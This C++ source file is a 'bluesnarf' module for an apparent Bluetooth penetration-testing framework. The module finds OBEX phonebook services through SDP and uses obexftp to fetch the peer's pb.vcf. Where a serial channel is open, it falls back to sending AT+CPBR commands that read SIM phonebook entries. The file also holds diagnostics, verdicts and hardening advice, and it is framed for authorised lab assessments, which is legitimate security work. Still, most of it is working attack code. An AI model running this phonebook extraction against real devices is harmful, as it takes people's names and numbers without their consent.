#include "core/bt.h"
#include "core/config.h"
#include "core/module.h"

#include <cctype>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <unistd.h>

namespace {
using namespace blueboy;

/// One OBEX service the peer advertises. Bluesnarfing is only possible where a
/// phonebook-bearing profile lives, so the module tracks which channel carries
/// what instead of guessing obexftp's default channel 10.
struct ObexEndpoint {
  std::string label;
  int channel = -1;
  std::string folder;      // folder that holds the phonebook, when known
  bool phonebook = false;  // can carry pb.vcf
  bool reachable = false;  // RFCOMM link opened
  std::string link;        // why it did or did not open
};

std::string lower(std::string s) {
  for (char &c : s)
    c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
  return s;
}

std::string trim(std::string s) {
  while (!s.empty() && (s.back() == '\n' || s.back() == '\r' || s.back() == ' '))
    s.pop_back();
  return s;
}

/// Translate obexftp's output into a cause. The tool prints warnings and keeps
/// retrying, so the exit code alone says very little about why the transfer
/// stopped.
std::string obex_diagnosis(const bt::ToolResult &tr) {
  if (tr.exit_code == -2)
    return "the OBEX session timed out: the peer is holding the link open for "
           "an authentication or user prompt";
  const std::string out = lower(tr.output);
  if (out.find("authentication") != std::string::npos ||
      out.find(" auth") != std::string::npos)
    return "the peer demanded OBEX authentication";
  if (out.find("connection refused") != std::string::npos)
    return "the RFCOMM channel refused the connection";
  if (out.find("failed: connect") != std::string::npos)
    return "the peer closed the OBEX connect request: the profile is off or "
           "the link needs an authenticated bond";
  if (out.find("uuid") != std::string::npos)
    return "the peer rejected the OBEX target header";
  if (out.find("return code 81") != std::string::npos ||
      out.find("return code 0x51") != std::string::npos)
    return "OBEX answered, but the peer does not implement that operation";
  if (tr.exit_code == 0)
    return "the OBEX session completed without the object";
  return "the OBEX session did not complete";
}

bool looks_like_listing(const std::string &out) {
  const std::string l = lower(out);
  return l.find("failed") == std::string::npos &&
         l.find("error") == std::string::npos;
}

/// Bluesnarfing: read the phonebook object from the peer's OBEX server (PBAP or
/// OBEX FTP), falling back to the AT interpreter when the device exposes a
/// serial channel. The channel is taken from SDP, because obexftp's default
/// connects to channel 10 and every modern phone puts OBEX elsewhere.
class Bluesnarf : public Module {
public:
  std::string name() const override { return "bluesnarf"; }
  std::string category() const override { return "offensive"; }
  std::string description() const override {
    return "Phonebook extraction over OBEX (PBAP/FTP), with AT fallback";
  }
  std::string cve() const override { return "CVE-2003-0618 (historic class)"; }
  std::string requirements() const override {
    return "obexftp, an OBEX phonebook profile, lab authorisation";
  }
  std::vector<std::string> option_help() const override {
    return {"--object <path>   OBEX object to fetch (default pb.vcf)",
            "--folder <path>   OBEX folder that holds it (default telecom)",
            "--channel <n>     RFCOMM channel, skipping SDP channel lookup"};
  }
  bool offensive() const override { return true; }
  std::string impact() const override {
    return "Reads the peer's phonebook object (names, numbers). Extracted data "
           "is written to the report directory and must be handled as PII.";
  }
  bool needs_bond(const ModuleContext &ctx) const override {
    // PBAP and OBEX file transfer are authenticated services; a phone that only
    // exposes Object Push does not justify a pairing request.
    if (ctx.opt_int("channel", 0) > 0)
      return true;
    std::string err;
    for (const auto &svc : bt::sdp_services(ctx.target, err)) {
      for (const uint16_t uuid : svc.classes) {
        if (uuid == 0x112F || uuid == 0x112E || uuid == 0x1106)
          return true;
      }
    }
    return false;
  }

  ModuleResult run(const ModuleContext &ctx) override {
    ModuleResult r;

    const std::string object =
        ctx.opt("object", ctx.config->get("bluesnarf", "object", "pb.vcf"));
    const std::string forced_folder = ctx.opt("folder");
    const int forced_channel = ctx.opt_int("channel", 0);

    std::string err;
    const auto services = bt::sdp_services(ctx.target, err);

    // --- 1. where can a phonebook possibly come from? ---------------------
    std::vector<ObexEndpoint> endpoints;
    auto add = [&endpoints](const std::string &label, int channel,
                            const std::string &folder, bool phonebook) {
      if (channel <= 0)
        return;
      for (const auto &e : endpoints)
        if (e.channel == channel)
          return;
      ObexEndpoint ep;
      ep.label = label;
      ep.channel = channel;
      ep.folder = folder;
      ep.phonebook = phonebook;
      endpoints.push_back(ep);
    };

    if (forced_channel > 0) {
      add("manual", forced_channel,
          forced_folder.empty() ? "telecom" : forced_folder, true);
      r.add("Channel supplied on the command line (" +
            std::to_string(forced_channel) + "), SDP channel lookup skipped");
    } else {
      for (const auto &svc : services) {
        for (const uint16_t uuid : svc.classes) {
          if (uuid == 0x112F)
            add("PBAP", svc.rfcomm_channel, "telecom", true);
          else if (uuid == 0x112E) // PBAP over OBEX, older phones
            add("PBAP", svc.rfcomm_channel, "telecom", true);
          else if (uuid == 0x1106)
            add("OBEX FTP", svc.rfcomm_channel, "", true);
          else if (uuid == 0x1105)
            add("Object Push", svc.rfcomm_channel, "", false);
        }
      }
      if (endpoints.empty() && !err.empty()) {
        r.summary = "SDP browsing failed, so no OBEX endpoint is known";
        r.conclude(Verdict::Inconclusive,
                   "the peer's service database could not be read, so the "
                   "phonebook endpoint was never reached");
        r.add("SDP: " + err);
        r.advise("Retry while the peer is discoverable, or pass --channel with "
                 "the OBEX channel from an earlier scan");
        return r;
      }
      if (endpoints.empty()) {
        r.summary = "No OBEX phonebook profile advertised by " + ctx.target;
        r.conclude(Verdict::NotVulnerable,
                   "the peer advertises no PBAP, OBEX FTP or Object Push "
                   "service, so there is no OBEX phonebook to read");
        r.advise("This is the expected posture on a hardened phone; no "
                 "unauthenticated file access is exposed");
        return r;
      }
    }

    std::string advert;
    for (const auto &e : endpoints)
      advert += (advert.empty() ? "" : ", ") + e.label + " ch " +
                std::to_string(e.channel);
    r.add((forced_channel > 0 ? "OBEX endpoint (--channel): "
                              : "OBEX endpoints in SDP: ") +
          advert);

    // Object Push is an OBEX service but it has no phonebook store: a device
    // that only offers OPP cannot be bluesnarled, and saying "nothing answered"
    // would suggest a failed attempt instead of the right answer.
    bool any_phonebook = false;
    for (const auto &e : endpoints)
      any_phonebook = any_phonebook || e.phonebook;
    if (!any_phonebook) {
      r.summary = "No phonebook-bearing OBEX profile on " + ctx.target;
      r.conclude(Verdict::NotVulnerable,
                 "only Object Push is advertised, and it carries no phonebook "
                 "object to read");
      r.advise("Object Push is not a bluesnarfing surface; keep it disabled "
               "anyway if the device does not need to receive files");
      return r;
    }

    // --- 2. can the RFCOMM link open at all? -----------------------------
    for (auto &e : endpoints) {
      int sock = -1;
      if (bt::rfcomm_connect(ctx.target, e.channel, 5000, sock)) {
        ::close(sock);
        e.reachable = true;
        e.link = "open";
      } else {
        e.link = "refused or timed out";
      }
      r.add(e.label + " ch " + std::to_string(e.channel) +
            ": RFCOMM link " + e.link);
    }

    // obexftp's -d takes an HCI index, not an address: a MAC there makes every
    // connect fail with "unknown error on connect".
    const int devid = bt::devid_from_iface(ctx.iface);
    const int timeout_ms =
        ctx.config->get_int("bluesnarf", "timeout_ms", 20000);

    // --- 3. try to read the phonebook object -----------------------------
    bool retrieved = false;
    bool browsed = false;
    std::string failure;

    if (!bt::tool_exists("obexftp")) {
      r.add("obexftp not installed; the OBEX path cannot be tried");
      r.advise("Install obexftp ('pacman -S obexftp') for the OBEX path");
    } else {
      // A probe that gave up after 5 s is not the last word: obexftp retries
      // the ACL setup itself, so a phone that is slow to answer can still be
      // reached. Try the endpoints that opened first, then one fallback, so a
      // failed probe does not silently skip the real attempt.
      std::vector<const ObexEndpoint *> order;
      for (const auto &e : endpoints)
        if (e.phonebook && e.reachable)
          order.push_back(&e);
      if (order.empty()) {
        for (const auto &e : endpoints)
          if (e.phonebook) {
            order.push_back(&e);
            break;
          }
        if (!order.empty())
          r.add("No RFCOMM probe succeeded; still trying " + order.front()->label +
                " ch " + std::to_string(order.front()->channel) +
                " because obexftp retries the link itself");
      }

      for (const ObexEndpoint *ep : order) {
        const ObexEndpoint &e = *ep;

        const std::string folder =
            forced_folder.empty() ? e.folder : forced_folder;
        const std::string base =
            std::filesystem::path(object).filename().string();
        const auto local =
            std::filesystem::path(ctx.output_dir) /
            ("bluesnarf_" + ctx.target + "_" + base);

        std::error_code ec;
        std::filesystem::create_directories(ctx.output_dir, ec);
        std::filesystem::remove(local, ec);

        std::vector<std::string> argv = {"obexftp", "-b", ctx.target, "-B",
                                         std::to_string(e.channel)};
        if (devid >= 0)
          argv.insert(argv.end(), {"-d", std::to_string(devid)});
        if (!folder.empty())
          argv.insert(argv.end(), {"-c", folder});
        argv.insert(argv.end(), {"-g", base, "-o", local.string()});

        const bt::ToolResult tr = bt::run_tool(argv, timeout_ms);
        r.add("obexftp " + e.label + " ch " + std::to_string(e.channel) +
              " exit " + std::to_string(tr.exit_code) + ": " +
              obex_diagnosis(tr));

        if (std::filesystem::exists(local, ec) && !ec &&
            std::filesystem::file_size(local, ec) > 0 && !ec) {
          std::ifstream in(local);
          std::ostringstream head;
          std::string line;
          int lines = 0;
          while (lines < 12 && std::getline(in, line)) {
            head << line << "\n";
            ++lines;
          }
          retrieved = true;
          r.success = true;
          r.summary = "Phonebook object retrieved from " + e.label + " ch " +
                      std::to_string(e.channel) + ": " + local.string();
          r.conclude(Verdict::Vulnerable,
                     "a phonebook object was read over OBEX without the peer "
                     "authorising the transfer");
          r.add("Preview (first 12 lines):\n" + head.str());
          r.advise("Move the export out of the report directory and delete it "
                   "at the end of the engagement");
          break;
        }

        failure = obex_diagnosis(tr);
        if (!tr.output.empty()) {
          std::string out = trim(tr.output);
          if (out.size() > 220)
            out = out.substr(0, 220) + "...";
          r.add("  tool: " + out);
        }

        // Browsing the folder proves whether OBEX answers at all before
        // authentication, which is a different finding from a blocked object.
        // Skipped after a timeout: the peer is not answering OBEX, so a second
        // 20 s wait would only add noise.
        if (tr.exit_code == -2)
          continue;
        std::vector<std::string> list_argv = {"obexftp", "-b", ctx.target, "-B",
                                              std::to_string(e.channel)};
        if (devid >= 0)
          list_argv.insert(list_argv.end(), {"-d", std::to_string(devid)});
        if (!folder.empty())
          list_argv.insert(list_argv.end(), {"-c", folder});
        list_argv.push_back("-l");

        const bt::ToolResult lt = bt::run_tool(list_argv, timeout_ms);
        if (looks_like_listing(lt.output) && lt.exit_code == 0 &&
            !trim(lt.output).empty()) {
          browsed = true;
          std::string out = trim(lt.output);
          if (out.size() > 220)
            out = out.substr(0, 220) + "...";
          r.add("Unauthenticated folder listing on " + e.label + ": " + out);
        }
      }
    }

    // --- 4. AT fallback, only on a real serial channel -------------------
    int spp = 0;
    for (const auto &svc : services) {
      if (svc.rfcomm_channel <= 0)
        continue;
      for (const uint16_t uuid : svc.classes)
        if (uuid == 0x1101) {
          spp = svc.rfcomm_channel;
          break;
        }
      if (spp > 0)
        break;
    }

    std::string at_book;
    if (!retrieved && spp > 0) {
      int sock = -1;
      if (bt::rfcomm_connect(ctx.target, spp, 5000, sock)) {
        bt::rfcomm_send(sock, "AT+CPBS=\"SM\"\r\n");
        bt::rfcomm_read(sock, 1500);
        bt::rfcomm_send(sock, "AT+CPBR=1,20\r\n");
        at_book = bt::rfcomm_read(sock, 4000);
        ::close(sock);
        r.add("Serial Port (SPP) ch " + std::to_string(spp) +
              " opened; AT+CPBR answered: " +
              (at_book.empty() ? "(nothing)" : trim(at_book).substr(0, 200)));
      } else {
        r.add("Serial Port (SPP) ch " + std::to_string(spp) +
              " did not open, so the AT fallback is unavailable");
      }
    }

    if (retrieved || !at_book.empty()) {
      r.success = true;
      if (at_book.empty())
        return r;
      r.summary = "Phonebook read through the AT interpreter on SPP ch " +
                  std::to_string(spp);
      r.conclude(Verdict::Vulnerable,
                 "the AT channel returned phonebook entries without "
                 "authentication");
      r.add("AT output: " + trim(at_book).substr(0, 400));
      r.advise("Report the exposure even if the SIM is empty: the AT "
               "interpreter itself is the vulnerability");
      r.advise("Require authentication on all RFCOMM services and disable SPP");
      return r;
    }

    // --- 5. nothing was read: say why, without claiming a defence --------
    std::string reason;
    if (browsed)
      reason = "OBEX answered without authentication (folder listing worked) "
               "but no phonebook content came back";
    else if (!failure.empty())
      reason = "no phonebook object was read: " + failure;
    else if (!bt::tool_exists("obexftp"))
      reason = "no OBEX client is installed, so the phonebook was not requested";
    else
      reason = "no phonebook endpoint answered";

    r.success = false;
    r.summary = "No phonebook object was read from " + ctx.target;
    r.conclude(Verdict::Inconclusive, reason);
    r.add("An unfinished bond or a peer that refuses OBEX is not proof that the "
          "profile is protected: this run sent requests and got no data");
    r.advise("Complete the pairing on the peer's screen and re-run; PBAP "
             "normally requires an authenticated link");
    r.advise("obexftp cannot answer a PBAP OBEX auth challenge; use a bonded "
             "PBAP client (obexd / python-obexftp) for a definitive result");
    r.advise("Disable PBAP, MAP and OBEX FTP on devices that do not need them, "
             "and keep them behind an authenticated link");
    return r;
  }
};

REGISTER_MODULE(Bluesnarf);
} // namespace
